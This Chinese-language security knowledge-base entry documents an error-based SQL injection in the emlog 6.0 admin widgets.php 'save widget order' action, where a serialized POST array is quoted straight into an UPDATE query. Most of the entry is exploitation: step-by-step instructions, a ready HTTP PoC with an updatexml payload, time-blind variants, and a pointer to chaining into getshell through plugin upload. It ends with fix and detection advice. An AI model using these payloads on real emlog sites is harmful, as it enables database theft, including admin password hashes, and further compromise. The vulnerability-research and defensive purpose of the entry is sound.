---
id: web-generic-sqli-emlog-admin-widgets-option-value-serialize-breakout
title: emlog 6.0 后台 widgets.php 保存组件排序：序列化数组被单引号包裹直插 UPDATE option_value，闭合引号报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: emlog-admin-widgets-updateoption-quote-breakout-sqli
tags:
- sqli
- php
- mysql
- emlog
- cms
- updatexml
- error-based
- update
- serialization
- backend
cve: []
severity: high
confidence: high
affected_versions: emlog 6.0
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1010
  verified_at: '2026-12-09T21:54:02+08:00'
  notes: 已对照原文与图10核对：widgets.php?action=compages 保存排序、wgnum 经 intval、widgets 数组仅 serialize 后经 updateOption 单引号包裹拼 UPDATE emlog_options、payload 闭合引号 updatexml 报错回显 root@localhost，SQL 文本与截图逐字吻合；Drop-in 说明：序列化长度前缀仅用于反序列化，SQL 层面注入成立。未验证点：原文未展示 emlog_options 表结构与 token 细节。
url: /docs/web/generic/sqli/web-generic-sqli-emlog-admin-widgets-option-value-serialize-breakout/
draft: false
kb_aliases:
- emlog 后台注入二
- updateOption 注入
- widgets 序列化注入
- 保存组件排序注入
- option_value 引号闭合注入
---

## 一句话结论

emlog 6.0 后台「保存组件排序」把 POST 的 `widgets` 数组先 `serialize()`，再经 `Option::updateOption()` 以 `"'$value'"` 单引号包裹拼进 `UPDATE emlog_options SET option_value=...`；数组元素里的单引号在序列化后原样保留，可闭合外层引号注入，配合 `query()` 的报错回显用 `updatexml` 读出数据。

## 原理

- 入口（`admin/widgets.php`）：
  ```php
  if ($action == 'compages') {
      $wgNum = isset($_POST['wgnum']) ? intval($_POST['wgnum']) : 1;   // 整型化，不可注入
      $widgets = isset($_POST['widgets']) ? serialize($_POST['widgets']) : '';
      Option::updateOption("widgets{$wgNum}", $widgets);
      ...
  }
  ```
  `$wgNum` 做了 `intval`，但 `$widgets` 只做了 `serialize()`，没有引号转义或白名单；序列化只是把数组转成字符串，用户输入中的单引号会原样保留在 `s:<长度>:"...";` 的字符串字面量里。
- Sink（`include/lib/option.php` 的 `updateOption`）：
  ```php
  static function updateOption($name, $value, $isSyntax = false) {
      $DB = Database::getInstance();
      $value = $isSyntax ? $value : "'$value'";
      $DB->query('UPDATE '.DB_PREFIX."options SET option_value=$value where option_name='$name'");
  }
  ```
  非 `$isSyntax` 路径给序列化结果两侧加单引号后整段拼进 SQL；攻击者在 `widgets[]` 元素中放 `archive' and updatexml(...) and '`，闭合后即注入。
- 实际 SQL 形态（原文抓包）：`UPDATE emlog_options SET option_value='a:3:{i:0;s:62:"archive' and updatexml(0x3a,concat(1,(select user())),1) and '";i:1;s:4:"link";i:2;s:6:"search";}' where option_name='widgets1'`——序列化文本中的单引号把 `option_value='...'` 截断，中间插入可执行表达式。
- 为什么能回显：`query()` 失败时页面输出数据库错误，截图回显 `XPATH syntax error: 'root@localhost'`，构成报错注入。
- 危害：后台会话持有者可读全库（管理员口令哈希、配置、密钥等），还可通过 `option_value` 写入持久化内容；后台注入可进一步与模板/插件上传组合成 getshell。

## 触发条件

- 目标为 emlog 6.0（原文审计版本）。
- 攻击者持有有效后台会话（「侧边栏组件管理 → 保存组件排序」为后台功能）。
- 后台存在 `widgets1`（或对应 `wgnum`）选项，`emlog_options` 表可写。
- 页面会回显 SQL 错误（报错注入前提）；不回显时可改时间盲注。

## 利用步骤

1. 登录后台进入「外观 → 侧边栏 → 组件管理」，点击「保存组件排序」，抓包得到 `POST /admin/widgets.php?action=compages`，正常请求体为 `widgets[]=archive&widgets[]=link&widgets[]=search&wgnum=1`。
2. 在第一个数组元素值后闭合单引号并插入报错表达式：
   `widgets[]=archive' and updatexml(0x3a,concat(1,(select user())),1) and '&widgets[]=link&widgets[]=search&wgnum=1`
3. 服务端先序列化数组，再拼成上文 SQL，`updatexml` 报错回显 `root@localhost`。
4. 替换 `select user()` 为 `select database()`、管理员口令字段等，按需用 `substr` 分段读取。
5. 无回显时可改用 `and if(...,sleep(2),0) and '` 形式做时间盲注（注意保持首尾引号成对，避免序列化长度前缀影响解析——长度前缀只用于反序列化，SQL 注入发生在文本层面）。

## PoC

```http
POST /admin/widgets.php?action=compages HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: <emlog 管理员会话>

widgets[]=archive' and updatexml(0x3a,concat(1,(select user())),1) and '&widgets[]=link&widgets[]=search&wgnum=1
```

服务端实际执行：

```sql
UPDATE emlog_options SET option_value='a:3:{i:0;s:62:"archive' and updatexml(0x3a,concat(1,(select user())),1) and '";i:1;s:4:"link";i:2;s:6:"search";}' where option_name='widgets1'
```

响应回显：

```text
SQL语句执行错误：UPDATE emlog_options SET ... XPATH syntax error: 'root@localhost'
```

## 变体与关联

- 变体：`wgnum` 经 `intval` 不可注入，但 `option_name='widgets{$wgNum}'` 决定了写入哪一组选项；payload 可放在任一 `widgets[]` 元素，只要闭合引号后语法完整。
- 变体：`$isSyntax=true` 的调用路径不会自动加引号（如备份恢复等），是另一类「值直接被当成 SQL 表达式」的注入面，需按调用点确认。
- 关联：[[web-generic-sqli-emlog-admin-tag-delete-numeric-array-key]]（同文章 tag.php 数字上下文注入）；[[web-generic-sqli-emlog-admin-getusers-like-concat]]（同产品 user.php LIKE 注入）；[[web-generic-file-upload-emlog-admin-plugin-zip-same-name-php-webshell]]（会话到手后的 getshell 组合）。
- 边界：若目标 emlog 版本把 `serialize()` 结果先 `addslashes` 或改用参数化查询，则失效；原文未测试 `wgnum` 非 1 的其他选项组。

## 检测与防御

- 根治：`updateOption` 改为预处理/参数化查询，`option_value` 作为绑定参数；`widgets` 输入按组件白名单校验，拒绝引号等特殊字符。
- 加固：`query()` 异常不输出数据库错误到页面；后台写操作统一参数化改造；数据库账号最小权限（去掉 FILE）。
- 检测：`/admin/widgets.php?action=compages` 请求体中出现 `'`、`updatexml`、`extractvalue`、`sleep`、`select` 等特征；`emlog_options` 表 option_value 出现异常 SQL 片段或报错日志。
